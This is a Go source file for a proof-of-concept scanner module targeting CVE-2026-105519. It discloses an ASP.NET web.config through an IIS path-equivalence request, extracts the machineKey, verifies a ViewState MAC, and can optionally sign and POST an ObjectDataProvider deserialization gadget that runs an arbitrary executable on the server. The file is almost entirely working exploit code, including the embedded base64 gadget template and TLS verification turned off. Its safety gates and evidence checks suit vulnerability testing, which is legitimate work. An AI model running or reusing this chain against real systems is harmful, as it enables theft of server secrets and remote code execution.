package poc

import (
	"context"
	"crypto/hmac"
	"crypto/sha1"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/xml"
	"fmt"
	"html"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"
)

const (
	// Default105519File is the protected file probed by the CVE-2026-105519
	// disclosure check. web.config is the default in the reference PoC and its
	// contents are unmistakable when disclosed.
	Default105519File = "web.config"

	// maxDisclosureBody is the maximum response body accepted as a disclosed
	// config. Normal web.config files are far smaller; this avoids treating a
	// large unrelated response as a disclosure.
	maxDisclosureBody = 2 << 20
)

var (
	hex64Re    = regexp.MustCompile(`(?i)^[0-9a-f]{64}$`)
	hex32Re    = regexp.MustCompile(`(?i)^[0-9a-f]{8}$`)
	sha256Re   = regexp.MustCompile(`(?i)^[0-9a-f]{64}$`)
	fileNameRe = regexp.MustCompile(`^[A-Za-z0-9_./-]+$`)
)

// Evidence105519 holds safe, non-secret evidence from a disclosure/preflight.
type Evidence105519 struct {
	File              string `json:"file,omitempty"`
	DirectStatus      int    `json:"direct_status,omitempty"`
	AttackStatus      int    `json:"attack_status,omitempty"`
	BodySHA256        string `json:"body_sha256,omitempty"`
	Disclosed         bool   `json:"disclosed,omitempty"`
	MachineKeyPresent bool   `json:"machine_key_present,omitempty"`
	Validation        string `json:"validation,omitempty"`
	Decryption        string `json:"decryption,omitempty"`
	ValidationKey     string `json:"validation_key,omitempty"` // "literal"|"autogenerate"|"isolateapps"|"missing"|"unknown"
	DecryptionKey     string `json:"decryption_key,omitempty"`
	CompatibilityMode string `json:"compatibility_mode,omitempty"`
	ViewStatePage     string `json:"viewstate_page,omitempty"`
	ViewStateStatus   int    `json:"viewstate_status,omitempty"`
	Generator         string `json:"generator,omitempty"`
	Preflight         string `json:"preflight,omitempty"` // passed|failed|skipped|undetermined
	ChainAttribution  string `json:"chain_attribution,omitempty"`
	RCEStatus         int    `json:"rce_status,omitempty"`
}

// Options105519 controls the CVE-2026-105519 probe.
type Options105519 struct {
	Files          []string
	ExpectedSHA256 string
	// ViewStatePage enables a safe legacy MAC preflight when config is disclosed.
	ViewStatePage string
	// RCE enables the actual ViewState gadget POST after preflight passes.
	// It requires ViewStatePage and explicit operator intent.
	RCE         bool
	Exe         string
	Args        string
	InsecureTLS bool
}

// Result105519 is a disclosure/preflight result.
type Result105519 struct {
	Attempted bool
	Verified  bool
	// PreflightPassed means the legacy ViewState MAC preflight passed.
	PreflightPassed bool
	// RCEDelivered means the signed ViewState payload was POSTed (execution unconfirmed).
	RCEDelivered bool
	Detail       string
	Evidence     Evidence105519
}

// AttackPath105519 builds the raw request path used by CVE-2026-105519.
// The path includes three backslashes before the second '?' as required by the
// IIS path-equivalence bypass.
func AttackPath105519(fileName, nonce string) string {
	return "/(X(A))/" + fileName + ".js/ssssss/..?\\..\\\\\\?rid=" + nonce
}

// DirectPath105519 is the normal path used as the control request.
func DirectPath105519(fileName, nonce string) string {
	return "/" + fileName + "?rid=" + nonce
}

// Verify105519 runs the CVE-2026-105519 protected-source disclosure probe with
// default settings (web.config, no expected hash, no RCE).
func Verify105519(ctx context.Context, site Site, timeout time.Duration) Result {
	return Verify105519WithOptions(ctx, site, timeout, Options105519{}).asResult()
}

// Verify105519WithOptions runs the CVE-2026-105519 probe with explicit options.
func Verify105519WithOptions(ctx context.Context, site Site, timeout time.Duration, opt Options105519) Result105519 {
	files := opt.Files
	if len(files) == 0 {
		files = []string{Default105519File}
	}
	expected := strings.ToLower(strings.TrimSpace(opt.ExpectedSHA256))
	if expected != "" && !sha256Re.MatchString(expected) {
		return Result105519{Attempted: true, Detail: "invalid --poc-105519-sha256 (want 64 hex chars)"}
	}

	var last Result105519
	for _, f := range files {
		f = strings.TrimSpace(f)
		if f == "" {
			continue
		}
		r := verify105519One(ctx, site, f, expected, timeout, opt)
		if r.Verified || r.PreflightPassed || r.RCEDelivered {
			return r
		}
		last = r
		// On clear "not vulnerable" keep trying other configured files only if
		// the user explicitly provided multiple; otherwise stop.
		if len(files) == 1 {
			return r
		}
	}
	if !last.Attempted {
		last = Result105519{Attempted: true, Detail: "no probe file configured"}
	}
	return last
}

func (r Result105519) asResult() Result {
	out := Result{Attempted: r.Attempted, Verified: r.Verified, Command: "CVE-2026-105519 disclosure probe (" + Default105519File + ")"}
	out.Reason = r.Detail
	if r.Evidence.File != "" {
		out.Command = "CVE-2026-105519 disclosure probe (" + r.Evidence.File + ")"
	}
	if r.Evidence.BodySHA256 != "" {
		out.Stdout = r.Evidence.File + " disclosed (sha256=" + r.Evidence.BodySHA256 + ", direct=" + fmt.Sprint(r.Evidence.DirectStatus) + ", crafted=" + fmt.Sprint(r.Evidence.AttackStatus) + ")"
	}
	out.ReadStatus = r.Evidence.AttackStatus
	out.SpawnStatus = r.Evidence.DirectStatus
	if r.Verified || r.PreflightPassed || r.RCEDelivered {
		out.Executed = true
	}
	return out
}

func verify105519One(ctx context.Context, site Site, fileName, expectedSHA256 string, timeout time.Duration, opt Options105519) Result105519 {
	res := Result105519{Attempted: true, Evidence: Evidence105519{File: fileName}}
	if !fileNameRe.MatchString(fileName) || strings.HasPrefix(fileName, "/") || strings.Contains(fileName, "..") {
		res.Detail = "invalid file name"
		return res
	}

	nonce := newNonce()
	directStatus, directBody, err := request(ctx, site, DirectPath105519(fileName, nonce), nil, timeout)
	if err != nil {
		res.Detail = "direct request failed: " + err.Error()
		return res
	}
	res.Evidence.DirectStatus = directStatus
	directHash := sha256Hex(directBody)
	if expectedSHA256 != "" && directHash == expectedSHA256 {
		res.Detail = "control failed: direct request already returned the protected content"
		return res
	}

	attackStatus, attackBody, err := request(ctx, site, AttackPath105519(fileName, nonce), nil, timeout)
	if err != nil {
		res.Detail = "crafted request failed: " + err.Error()
		return res
	}
	res.Evidence.AttackStatus = attackStatus
	res.Evidence.BodySHA256 = sha256Hex(attackBody)

	disclosed := false
	switch {
	case expectedSHA256 != "":
		if res.Evidence.BodySHA256 == expectedSHA256 {
			disclosed = true
			res.Detail = "crafted request returned the expected protected file content"
		} else if is105519BlockedStatus(attackStatus) {
			res.Detail = fmt.Sprintf("not vulnerable: crafted request returned HTTP %d", attackStatus)
			return res
		} else {
			res.Detail = fmt.Sprintf("undetermined: crafted request returned HTTP %d with unexpected content", attackStatus)
			return res
		}
	default:
		if is105519BlockedStatus(attackStatus) {
			res.Detail = fmt.Sprintf("not vulnerable: crafted request returned HTTP %d", attackStatus)
			return res
		}
		if attackStatus != 200 {
			res.Detail = fmt.Sprintf("undetermined: crafted request returned HTTP %d", attackStatus)
			return res
		}
		if len(attackBody) == 0 || len(attackBody) > maxDisclosureBody {
			res.Detail = "undetermined: crafted response body size is not a plausible config disclosure"
			return res
		}
		if bytesEqual(attackBody, directBody) {
			res.Detail = "control failed: crafted response matched direct response"
			return res
		}
		if !looksLikeDisclosedConfig(fileName, attackBody) {
			res.Detail = "undetermined: crafted response did not look like disclosed ASP.NET configuration"
			return res
		}
		if looksLikeDisclosedConfig(fileName, directBody) && directStatus == 200 {
			res.Detail = "control failed: direct request already returned configuration content"
			return res
		}
		disclosed = true
		res.Detail = "crafted request disclosed protected ASP.NET configuration content"
	}

	res.Verified = disclosed
	res.Evidence.Disclosed = disclosed
	if !disclosed {
		return res
	}

	// Safe machineKey analysis (no secret values reported).
	mk := parseMachineKey(attackBody)
	if mk.present {
		res.Evidence.MachineKeyPresent = true
		res.Evidence.Validation = mk.validation
		res.Evidence.Decryption = mk.decryption
		res.Evidence.ValidationKey = mk.validationKeyState
		res.Evidence.DecryptionKey = mk.decryptionKeyState
		res.Evidence.CompatibilityMode = mk.compatibilityMode
		res.Detail += formatMachineKeyEvidence(mk)
	}

	// Optional safe ViewState preflight (no gadget POST).
	if strings.TrimSpace(opt.ViewStatePage) != "" && mk.present {
		pre := preflightViewState(ctx, site, timeout, opt.ViewStatePage, mk)
		res.Evidence.ViewStatePage = opt.ViewStatePage
		res.Evidence.ViewStateStatus = pre.status
		res.Evidence.Generator = pre.generator
		res.Evidence.Preflight = pre.state
		res.Evidence.ChainAttribution = pre.attribution
		if pre.detail != "" {
			res.Detail += " | viewstate preflight: " + pre.detail
		}
		if pre.state == "passed" {
			res.PreflightPassed = true
		}
		// Optional real RCE payload POST (explicitly enabled only).
		if opt.RCE && pre.state == "passed" {
			rce := deliverViewStateRCE(ctx, site, timeout, opt, pre, mk.validationKey)
			res.Evidence.RCEStatus = rce.status
			if rce.detail != "" {
				res.Detail += " | rce: " + rce.detail
			}
			if rce.delivered {
				res.RCEDelivered = true
			}
		}
	}

	return res
}

type machineKeyInfo struct {
	present            bool
	validation         string
	decryption         string
	validationKey      string
	decryptionKey      string
	validationKeyState string
	decryptionKeyState string
	compatibilityMode  string
}

func parseMachineKey(body []byte) machineKeyInfo {
	// Minimal extraction without full XML schema assumptions.
	// Never return key material.
	lower := strings.ToLower(string(body))
	if !strings.Contains(lower, "<machinekey") {
		return machineKeyInfo{}
	}
	info := machineKeyInfo{present: true, validation: "unknown", decryption: "unknown", validationKeyState: "missing", decryptionKeyState: "missing"}
	info.validation = attrValue(lower, "validation")
	info.decryption = attrValue(lower, "decryption")
	info.validationKey = attrValueOriginal(body, "validationKey")
	info.decryptionKey = attrValueOriginal(body, "decryptionKey")
	info.compatibilityMode = attrValue(lower, "compatibilitymode")
	info.validationKeyState = classifyKey(info.validationKey)
	info.decryptionKeyState = classifyKey(info.decryptionKey)
	if info.validation == "" {
		info.validation = "unknown"
	}
	if info.decryption == "" {
		info.decryption = "unknown"
	}
	return info
}

func attrValue(lower, name string) string {
	// case-insensitive attribute lookup in raw markup
	re := regexp.MustCompile(`(?i)\b` + regexp.QuoteMeta(name) + `\s*=\s*("([^"]*)"|'([^']*)')`)
	m := re.FindStringSubmatch(lower)
	if len(m) == 0 {
		return ""
	}
	if m[2] != "" {
		return m[2]
	}
	return m[3]
}

func attrValueOriginal(body []byte, name string) string {
	re := regexp.MustCompile(`(?i)\b` + regexp.QuoteMeta(name) + `\s*=\s*("([^"]*)"|'([^']*)')`)
	m := re.FindSubmatch(body)
	if len(m) == 0 {
		return ""
	}
	if len(m[2]) > 0 {
		return string(m[2])
	}
	return string(m[3])
}

func classifyKey(v string) string {
	v = strings.TrimSpace(v)
	if v == "" {
		return "missing"
	}
	lv := strings.ToLower(v)
	if lv == "autogenerate" || strings.HasPrefix(lv, "autogenerate,") || strings.HasSuffix(lv, ",isolateapps") {
		if strings.Contains(lv, "isolateapps") {
			return "autogenerate,isolateapps"
		}
		return "autogenerate"
	}
	if hex64Re.MatchString(v) || regexp.MustCompile(`(?i)^[0-9a-f]{32,}$`).MatchString(v) {
		return "literal-hex"
	}
	return "present"
}

func formatMachineKeyEvidence(mk machineKeyInfo) string {
	parts := []string{"machineKey present"}
	if mk.validation != "unknown" && mk.validation != "" {
		parts = append(parts, "validation="+strings.ToUpper(mk.validation))
	}
	if mk.decryption != "unknown" && mk.decryption != "" {
		parts = append(parts, "decryption="+strings.ToUpper(mk.decryption))
	}
	parts = append(parts, "validationKey="+mk.validationKeyState)
	if mk.decryptionKeyState != "missing" {
		parts = append(parts, "decryptionKey="+mk.decryptionKeyState)
	}
	if mk.compatibilityMode != "" {
		parts = append(parts, "compatibilityMode="+mk.compatibilityMode)
	}
	return " (" + strings.Join(parts, ", ") + ")"
}

type viewStatePreflight struct {
	status      int
	generator   string
	state       string
	detail      string
	attribution string
}

func preflightViewState(ctx context.Context, site Site, timeout time.Duration, page string, mk machineKeyInfo) viewStatePreflight {
	if !strings.HasPrefix(page, "/") {
		return viewStatePreflight{state: "undetermined", detail: "viewstate page must be an absolute path"}
	}
	status, body, err := request(ctx, site, page, nil, timeout)
	if err != nil {
		return viewStatePreflight{state: "undetermined", detail: "request failed: " + err.Error()}
	}
	out := viewStatePreflight{status: status}
	if status != 200 {
		out.state = "undetermined"
		out.detail = fmt.Sprintf("page returned HTTP %d", status)
		return out
	}
	fields := parseHiddenFields(string(body))
	generator := strings.TrimSpace(fields["__VIEWSTATEGENERATOR"])
	viewStateB64 := strings.TrimSpace(fields["__VIEWSTATE"])
	out.generator = generator
	if !hex32Re.MatchString(generator) {
		out.state = "undetermined"
		out.detail = "missing or non-legacy __VIEWSTATEGENERATOR"
		return out
	}
	if viewStateB64 == "" {
		out.state = "undetermined"
		out.detail = "missing __VIEWSTATE"
		return out
	}
	vs, err := base64.StdEncoding.DecodeString(viewStateB64)
	if err != nil {
		out.state = "undetermined"
		out.detail = "invalid __VIEWSTATE base64"
		return out
	}
	if len(vs) <= 20 {
		out.state = "undetermined"
		out.detail = "__VIEWSTATE too short"
		return out
	}
	if mk.validationKeyState != "literal-hex" {
		out.state = "skipped"
		out.detail = "machineKey validationKey is not a literal hex key"
		return out
	}
	if strings.ToUpper(strings.TrimSpace(mk.validation)) != "SHA1" {
		out.state = "skipped"
		out.detail = "validation algorithm is not SHA1 (legacy preflight only supports SHA1)"
		return out
	}
	mac := legacyMAC(vs[:len(vs)-20], mk.validationKey, generator)
	if !hmac.Equal(mac, vs[len(vs)-20:]) {
		out.state = "failed"
		out.detail = "captured __VIEWSTATE failed legacy SHA1 MAC preflight"
		return out
	}
	out.state = "passed"
	out.detail = "captured __VIEWSTATE passed legacy SHA1 MAC preflight"
	out.attribution = "disclosed-machineKey"
	return out
}

func parseHiddenFields(body string) map[string]string {
	out := map[string]string{}
	// simple attribute extraction for hidden inputs
	re := regexp.MustCompile(`(?is)<input\b([^>]*?)>`)
	attrRe := regexp.MustCompile(`(?is)\b([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*("([^"]*)"|'([^']*)')`)
	for _, m := range re.FindAllStringSubmatch(body, -1) {
		attrs := map[string]string{}
		for _, a := range attrRe.FindAllStringSubmatch(m[1], -1) {
			key := strings.ToLower(a[1])
			val := a[3]
			if val == "" {
				val = a[4]
			}
			attrs[key] = html.UnescapeString(val)
		}
		if strings.ToLower(attrs["type"]) != "hidden" {
			continue
		}
		name := attrs["name"]
		if name == "" {
			continue
		}
		out[name] = attrs["value"]
	}
	return out
}

func legacyMAC(data []byte, validationKeyHex, generator string) []byte {
	key, err := hex.DecodeString(strings.TrimSpace(validationKeyHex))
	if err != nil {
		return nil
	}
	gen, err := strconv.ParseUint(generator, 16, 32)
	if err != nil {
		return nil
	}
	pageHash := []byte{byte(gen), byte(gen >> 8), byte(gen >> 16), byte(gen >> 24)}
	m := hmac.New(sha1.New, key)
	m.Write(data)
	m.Write(pageHash)
	return m.Sum(nil)
}

type rceDelivery struct {
	status    int
	delivered bool
	detail    string
}

func deliverViewStateRCE(ctx context.Context, site Site, timeout time.Duration, opt Options105519, pre viewStatePreflight, validationKeyHex string) rceDelivery {
	// Safety gate: require explicit target/page/command and RCE flag.
	if !opt.RCE {
		return rceDelivery{detail: "rce not enabled"}
	}
	if strings.TrimSpace(opt.Exe) == "" {
		return rceDelivery{detail: "missing --poc-105519-exe"}
	}
	if strings.TrimSpace(pre.generator) == "" {
		return rceDelivery{detail: "missing generator"}
	}
	if strings.TrimSpace(validationKeyHex) == "" {
		return rceDelivery{detail: "missing validation key"}
	}
	// Build LosFormatter/ObjectDataProvider gadget payload (based on reference PoC).
	payload, err := buildViewStatePayload(opt.Exe, opt.Args)
	if err != nil {
		return rceDelivery{detail: "payload build failed: " + err.Error()}
	}
	signed, err := signViewState(payload, validationKeyHex, pre.generator)
	if err != nil {
		return rceDelivery{detail: "signing failed: " + err.Error()}
	}
	form := map[string]string{
		"__VIEWSTATE":          signed,
		"__VIEWSTATEGENERATOR": pre.generator,
	}
	status, body, err := postViewState(ctx, site, opt.ViewStatePage, timeout, form)
	if err != nil {
		return rceDelivery{detail: "post failed: " + err.Error()}
	}
	lower := strings.ToLower(string(body))
	if strings.Contains(lower, "validation of viewstate mac failed") || strings.Contains(lower, "failed integrity check") {
		return rceDelivery{status: status, detail: fmt.Sprintf("HTTP %d MAC rejected", status)}
	}
	// Delivery is not proof of command execution.
	return rceDelivery{status: status, delivered: true, detail: fmt.Sprintf("HTTP %d payload delivered (execution unconfirmed; verify side effect)", status)}
}

// NOTE: build/sign helpers below are used by a higher-level function that still
// holds the key in memory only.
func buildViewStatePayload(exe, args string) ([]byte, error) {
	// Reuse the exact template strategy from the reference PoC.
	const templateB64 = "/wEykgcAAQAAAP////8BAAAAAAAAAAwCAAAAXk1pY3Jvc29mdC5Qb3dlclNoZWxsLkVkaXRvciwgVmVyc2lvbj0zLjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPTMxYmYzODU2YWQzNjRlMzUFAQAAAEJNaWNyb3NvZnQuVmlzdWFsU3R1ZGlvLlRleHQuRm9ybWF0dGluZy5UZXh0Rm9ybWF0dGluZ1J1blByb3BlcnRpZXMBAAAAD0ZvcmVncm91bmRCcnVzaAECAAAABgMAAAC0BTxPYmplY3REYXRhUHJvdmlkZXIgSXNJbml0aWFsTG9hZEVuYWJsZWQ9IkZhbHNlIiBNZXRob2ROYW1lPSJTdGFydCIgeG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZngvMjAwNi94YW1sL3ByZXNlbnRhdGlvbiIgeG1sbnM6c2Q9ImNsci1uYW1lc3BhY2U6U3lzdGVtLkRpYWdub3N0aWNzO2Fzc2VtYmx5PVN5c3RlbSIgeG1sbnM6eD0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS93aW5meC8yMDA2L3hhbWwiPg0KICA8T2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KICAgIDxzZDpQcm9jZXNzPg0KICAgICAgPHNkOlByb2Nlc3MuU3RhcnRJbmZvPg0KICAgICAgICA8c2Q6UHJvY2Vzc1N0YXJ0SW5mbyBQYXNzd29yZD0ie3g6TnVsbH0iIFN0YW5kYXJkRXJyb3JFbmNvZGluZz0ie3g6TnVsbH0iIFN0YW5kYXJkT3V0cHV0RW5jb2Rpbmc9Int4Ok51bGx9IiBBcmd1bWVudHM9IkFSR1NQTEFDRUhPTERFUkFSR1NQTEFDRUhPTERFUiIgRG9tYWluPSIiIEZpbGVOYW1lPSJDOlxGSUxFUExBQ0VIT0xERVIuZXhlIiBMb2FkVXNlclByb2ZpbGU9IkZhbHNlIiBVc2VyTmFtZT0iIiAvPg0KICAgICAgPC9zZDpQcm9jZXNzLlN0YXJ0SW5mbz4NCiAgICA8L3NkOlByb2Nlc3M+DQogIDwvT2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KPC9PYmplY3REYXRhUHJvdmlkZXI+Cw=="
	data, err := base64.StdEncoding.DecodeString(templateB64)
	if err != nil {
		return nil, err
	}
	if len(data) < 3 || data[0] != 0xff || data[1] != 0x01 || data[2] != 0x32 {
		return nil, fmt.Errorf("unexpected template header")
	}
	streamLen, off := read7(data, 3)
	if off+streamLen != len(data) {
		return nil, fmt.Errorf("template length mismatch")
	}
	stream := append([]byte(nil), data[off:]...)
	argsEsc := xmlEscape(args)
	exeEsc := xmlEscape(exe)
	replacements := []struct{ old, new string }{
		{"ARGSPLACEHOLDERARGSPLACEHOLDER", argsEsc},
		{`C:\FILEPLACEHOLDER.exe`, exeEsc},
	}
	for _, r := range replacements {
		stream2, err := replacePrefixedXAML(stream, r.old, r.new)
		if err != nil {
			return nil, err
		}
		stream = stream2
	}
	out := []byte{0xff, 0x01, 0x32}
	out = append(out, write7(len(stream))...)
	out = append(out, stream...)
	return out, nil
}

func xmlEscape(s string) string {
	// minimal XML escaping matching reference behavior
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;")
	return r.Replace(s)
}

func read7(data []byte, offset int) (int, int) {
	value, shift := 0, 0
	for {
		if offset >= len(data) {
			return value, offset
		}
		b := data[offset]
		offset++
		value |= int(b&0x7f) << shift
		shift += 7
		if b&0x80 == 0 {
			return value, offset
		}
	}
}

func write7(n int) []byte {
	var out []byte
	for {
		b := byte(n & 0x7f)
		n >>= 7
		if n != 0 {
			out = append(out, b|0x80)
		} else {
			out = append(out, b)
			return out
		}
	}
}

func prefixedXAML(data []byte) (int, int, int, error) {
	start := bytesIndex(data, []byte("<ObjectDataProvider "))
	endMarker := []byte("</ObjectDataProvider>")
	endRel := bytesIndex(data[start:], endMarker)
	if start < 0 || endRel < 0 {
		return 0, 0, 0, fmt.Errorf("xaml markers not found")
	}
	end := start + endRel + len(endMarker)
	for width := 1; width <= 5 && start-width >= 0; width++ {
		l, off := read7(data, start-width)
		if off == start && l == end-start {
			return start - width, start, end, nil
		}
	}
	return 0, 0, 0, fmt.Errorf("xaml length prefix not found")
}

func replacePrefixedXAML(stream []byte, old, new string) ([]byte, error) {
	prefixStart, start, end, err := prefixedXAML(stream)
	if err != nil {
		return nil, err
	}
	xaml := string(stream[start:end])
	if strings.Count(xaml, old) != 1 {
		return nil, fmt.Errorf("placeholder not unique")
	}
	repl := []byte(strings.Replace(xaml, old, new, 1))
	out := make([]byte, 0, prefixStart+len(repl)+len(stream)-end+8)
	out = append(out, stream[:prefixStart]...)
	out = append(out, write7(len(repl))...)
	out = append(out, repl...)
	out = append(out, stream[end:]...)
	return out, nil
}

func bytesIndex(b, sub []byte) int {
	return strings.Index(string(b), string(sub))
}

// signViewState signs payload with legacy SHA1 MAC (key kept in memory only).
func signViewState(payload []byte, validationKeyHex, generator string) (string, error) {
	mac := legacyMAC(payload, validationKeyHex, generator)
	if len(mac) == 0 {
		return "", fmt.Errorf("invalid validation key")
	}
	out := append(append([]byte{}, payload...), mac...)
	return base64.StdEncoding.EncodeToString(out), nil
}

// postViewState sends a signed __VIEWSTATE as form POST.
func postViewState(ctx context.Context, site Site, page string, timeout time.Duration, form map[string]string) (int, []byte, error) {
	u := &url.URL{Scheme: site.Scheme, Host: fmt.Sprintf("%s:%d", site.Host, site.Port), Path: page}
	values := url.Values{}
	for k, v := range form {
		values.Set(k, v)
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, u.String(), strings.NewReader(values.Encode()))
	if err != nil {
		return 0, nil, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "nemesscan/1.0")
	if site.Name != "" {
		req.Host = site.Name
	}
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true, ServerName: site.Name}} //nolint:gosec // explicit PoC mode
	client := &http.Client{Timeout: timeout, Transport: tr, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
	return resp.StatusCode, b, nil
}

func is105519BlockedStatus(status int) bool {
	switch status {
	case 400, 401, 403, 404, 410, 440, 500:
		return true
	default:
		return false
	}
}

func sha256Hex(b []byte) string {
	sum := sha256.Sum256(b)
	return hex.EncodeToString(sum[:])
}

func bytesEqual(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

func looksLikeDisclosedConfig(fileName string, body []byte) bool {
	if len(body) == 0 {
		return false
	}
	lower := strings.ToLower(string(body))
	if strings.Contains(lower, "<html") && strings.Contains(lower, "</html") && !strings.Contains(lower, "<configuration") {
		return false
	}
	name := strings.ToLower(fileName)
	if strings.HasSuffix(name, ".config") || name == "web.config" {
		hasConfig := strings.Contains(lower, "<configuration")
		if !hasConfig {
			return false
		}
		markers := []string{
			"<system.web",
			"<appsettings",
			"<connectionstrings",
			"<system.webserver",
			"<runtime",
			"machinekey",
			"<authentication",
			"<authorization",
		}
		for _, m := range markers {
			if strings.Contains(lower, m) {
				return true
			}
		}
		return strings.Contains(lower, "</configuration>") || strings.Contains(lower, "<configuration")
	}
	if strings.IndexByte(lower, 0) >= 0 {
		return false
	}
	return false
}

// Ensure xml import used.
var _ = xml.Name{}
var _ = time.Second
